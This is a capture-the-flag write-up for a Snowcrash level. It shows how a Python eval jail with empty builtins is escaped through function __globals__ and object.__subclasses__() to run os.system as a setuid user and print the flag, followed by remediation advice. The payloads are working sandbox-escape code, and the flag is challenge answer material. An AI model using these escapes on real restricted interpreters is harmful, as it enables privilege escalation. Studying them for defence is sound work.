# Snowcrash - Level 07

**Objective:** read the flag `flag07`.

---

## Reconnaissance

```bash
level07@snowcrash:~$ cat README
Session validator v2.1.4 - restricted access

level07@snowcrash:~$ whoami
level07

level07@snowcrash:~$ ls -la
Validator: name 'ls' is not defined
```

`Validator: name 'ls' is not defined` isn't a shell error, it's a Python `NameError` wrapped by a handler. Confirmed with a bogus command:

```bash
level07@snowcrash:~$ clear
Validator: name 'clear' is not defined

level07@snowcrash:~$ __builtins__
{}
```

We're inside `eval()`/`exec()` with `__builtins__` stripped to `{}` - not a real shell.

```bash
level07@snowcrash:~$ ls -la /opt/snowcrash/level07/
-rw-r----- 1 root  level07 ... jail.py
-rw-r----- 1 root  level07 ... prisonlib.pyc
-rwsr-x--- 1 flag07 level07 ... snowcrash
```

`snowcrash` is setuid `flag07` and runs `jail.py`, which `eval`'s our input against a whitelist dict (`ls`, `cat`, `id`, `whoami`, `find`, `exit`) with `__builtins__ = {}`.

---

## Vulnerability

`__builtins__ = {}` only blocks **bare-name** resolution in the eval scope. It does nothing to **attribute access**. The whitelisted helpers (e.g. `cat`) are normal Python function objects defined in `jail.py`, and every function carries a live reference to its defining module's namespace via `__globals__` - unstripped, unrestricted.

```bash
level07@snowcrash:~$ cat
<function cat at 0x7f2a1c0b3e18>

level07@snowcrash:~$ cat('foo')
Validator: cat: /home/level07/foo: No such file or directory
```

`cat` is pure Python, not a binary - so it drags its whole module scope with it.

```bash
level07@snowcrash:~$ cat.__globals__.keys()
dict_keys(['__name__', '__builtins__', 'os', 'subprocess', 'open', 'cat', 'ls', 'id', 'whoami', 'find', 'exit'])
```

The real, unstripped `__builtins__` and `os` module are sitting right there.

→ `cat.__globals__['os'].system(...)` runs as `flag07` (via the setuid binary), fully bypassing the jail.

---

## Exploitation

```bash
level07@snowcrash:~$ cat.__globals__['os'].system('cat /home/flag07/.flag')
fiumuikeil8rung8ahcuiperb
0
```

### Alternative route (no `__globals__` needed)

If helper functions were ever locked down, the object graph itself still leaks everything via `object.__subclasses__()`:

```bash
level07@snowcrash:~$ ().__class__.__base__.__subclasses__()[155]
<class 'os._wrap_close'>

level07@snowcrash:~$ ().__class__.__base__.__subclasses__()[155].__init__.__globals__['system']('cat /home/flag07/.flag')
fiumuikeil8rung8ahcuiperb
0
```

---

## Flag

```text
fiumuikeil8rung8ahcuiperb
```

---

## Remediation

- Don't rely on `__builtins__ = {}` for sandboxing - it only blocks bare-name lookup, not attribute traversal.
- Never define helper functions inside the privileged module and expose them to untrusted `eval`; their `__globals__` leaks the whole module namespace.
- `object.__subclasses__()` reaches every loaded class regardless of scope restrictions.
- Enforce real OS-level isolation instead: seccomp, user namespaces, or a container sandbox (e.g. `bubblewrap`).
- Don't combine setuid binaries with interpreted languages - drop privileges or isolate the worker process entirely
